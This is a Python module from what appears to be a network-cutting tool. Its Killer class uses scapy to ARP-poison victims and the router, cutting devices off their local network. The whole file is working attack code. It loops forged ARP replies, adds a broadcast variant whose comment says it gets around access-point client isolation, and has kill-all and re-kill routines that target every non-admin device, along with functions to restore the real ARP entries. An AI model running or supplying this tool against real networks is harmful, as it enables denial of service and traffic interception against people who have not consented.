from scapy.all import ARP, Ether, sendp
from time import sleep
from models.device import Device
from tools.utils import threaded, get_default_iface
from constants import *


class Killer:
    def __init__(self, router=DUMMY_ROUTER):
        self.iface = get_default_iface()
        self.router = router
        self.killed: dict[str, Device] = {}
        self.storage: dict[str, Device] = {}

    @threaded
    def kill(self, victim: Device, wait_after=1):
        """
        Spoofing victim - ARP poisoning
        """
        if victim.mac in self.killed:
            print(victim.mac, 'is already killed.')
            return

        if self.iface.name == 'NULL':
            print(f'[Killer] Refusing to kill {victim.mac} — no valid interface resolved.')
            return

        self.killed[victim.mac] = victim

        # Get your own MAC address
        my_mac = self.iface.mac

        # Cheat Victim: Tell victim that router's IP is at YOUR MAC (unicast reply)
        to_victim = Ether(dst=victim.mac) / ARP(
            op=2,                    # ARP Reply
            psrc=self.router.ip,     # Router's IP
            hwsrc=my_mac,            # YOUR MAC (the spoof)
            hwdst=victim.mac,        # Victim's MAC
            pdst=victim.ip           # Victim's IP
        )

        # Same claim, but broadcast — some APs with client/band isolation
        # only drop direct unicast frames between clients while still
        # flooding broadcast frames, so this can reach victims that the
        # unicast reply above can't.
        to_victim_broadcast = Ether(dst=GLOBAL_MAC) / ARP(
            op=1,                    # ARP Request (gratuitous-style)
            psrc=self.router.ip,     # Router's IP
            hwsrc=my_mac,            # YOUR MAC (the spoof)
            hwdst=GLOBAL_MAC,
            pdst=victim.ip
        )

        print('to_victim but all in string:')
        print(to_victim.summary())

        # Cheat Router: Tell router that victim's IP is at YOUR MAC
        to_router = Ether(dst=self.router.mac) / ARP(
            op=2,                    # ARP Reply
            psrc=victim.ip,          # Victim's IP
            hwsrc=my_mac,            # YOUR MAC (the spoof)
            hwdst=self.router.mac,   # Router's MAC
            pdst=self.router.ip      # Router's IP
        )

        print('to_router but all in string:')
        print(to_router.summary())
        print('Interface:', self.iface.name)
        print('killed', victim.mac)

        while victim.mac in self.killed and self.iface.name != 'NULL':
            try:
                # Send packets to both victim and router
                sendp(to_victim, iface=self.iface.name, verbose=0)
                sendp(to_victim_broadcast, iface=self.iface.name, verbose=0)
                sendp(to_router, iface=self.iface.name, verbose=0)
            except PermissionError as e:
                print(f'[Killer] Permission denied sending ARP packets for {victim.mac}: {e}')
                self.killed.pop(victim.mac, None)
                break
            except Exception as e:
                print(f'[Killer] Error sending ARP packets for {victim.mac}: {e}')
                break
            sleep(wait_after)

    @threaded
    def unkill(self, victim: Device):
        """
        Unspoofing victim - Restore ARP cache to original state
        """
        self.killed.pop(victim.mac, None)  # Safe pop with default

        # Fix Victim: Tell victim the router's REAL MAC
        to_victim = Ether(dst=victim.mac) / ARP(
            op=2,                        # ARP Reply (not request)
            psrc=self.router.ip,         # Router's IP
            hwsrc=self.router.mac,       # Router's REAL MAC
            hwdst=victim.mac,            # Victim's MAC
            pdst=victim.ip               # Victim's IP
        )

        # Fix Router: Tell router the victim's REAL MAC
        to_router = Ether(dst=self.router.mac) / ARP(
            op=2,                        # ARP Reply (not request)
            psrc=victim.ip,              # Victim's IP
            hwsrc=victim.mac,            # Victim's REAL MAC
            hwdst=self.router.mac,       # Router's MAC
            pdst=self.router.ip          # Router's IP
        )

        if self.iface.name != 'NULL':
            # Send multiple packets to ensure cache is updated
            print(f'Restoring ARP cache for {victim.mac}')
            for _ in range(5):  # Send 5 times for reliability
                try:
                    sendp(to_victim, iface=self.iface.name, verbose=0)
                    sendp(to_router, iface=self.iface.name, verbose=0)
                except PermissionError as e:
                    print(f'[Killer] Permission denied restoring ARP cache for {victim.mac}: {e}')
                    break
                except Exception as e:
                    print(f'[Killer] Error restoring ARP cache for {victim.mac}: {e}')
                    break
                sleep(0.1)  # Small delay between sends

            print(f'Restored ARP cache for {victim.mac}')

        print('unkilled', victim.mac)

    def kill_all(self, device_list: list[Device], exclude_macs: set = frozenset()):
        """
        Safely kill all devices
        """
        for device in device_list[:]:
            if device.admin or device.mac in exclude_macs:
                continue
            if device.mac not in self.killed:
                self.kill(device)

    def unkill_all(self, restore=False):
        """
        Safely unkill all devices killed previously.
        When restore=True, sends a single-pass ARP restoration for each device.
        """
        for mac, victim in list(self.killed.items()):
            self.killed.pop(mac, None)
            if restore and self.iface.name != 'NULL':
                try:
                    to_victim = Ether(dst=victim.mac) / ARP(
                        op=2, psrc=self.router.ip, hwsrc=self.router.mac,
                        hwdst=victim.mac, pdst=victim.ip
                    )
                    to_router = Ether(dst=self.router.mac) / ARP(
                        op=2, psrc=victim.ip, hwsrc=victim.mac,
                        hwdst=self.router.mac, pdst=self.router.ip
                    )
                    sendp(to_victim, iface=self.iface.name, verbose=0)
                    sendp(to_router, iface=self.iface.name, verbose=0)
                except Exception as e:
                    print(f'[Killer] Error restoring {mac}: {e}')
            print('unkilled', mac)

    def store(self):
        """
        Save a copy of previously killed devices
        """
        self.storage = dict(self.killed)

    def release(self):
        """
        Remove the stored copy of killed devices
        """
        self.storage = {}

    def rekill_stored(self, new_devices: list[Device], exclude_macs: set = frozenset()):
        """
        Re-kill old devices in self.storage
        """
        for _, old in self.storage.items():
            for new in new_devices:
                # Update old killed with newer ip
                if old.mac == new.mac:
                    old.ip = new.ip
                    break

            # Update new_devices with those it does not have
            if all(old.mac != new.mac for new in new_devices):
                print(f'Updating with old device: {old}')
                new_devices.append(old)

            if old.mac in exclude_macs:
                continue

            self.kill(old)
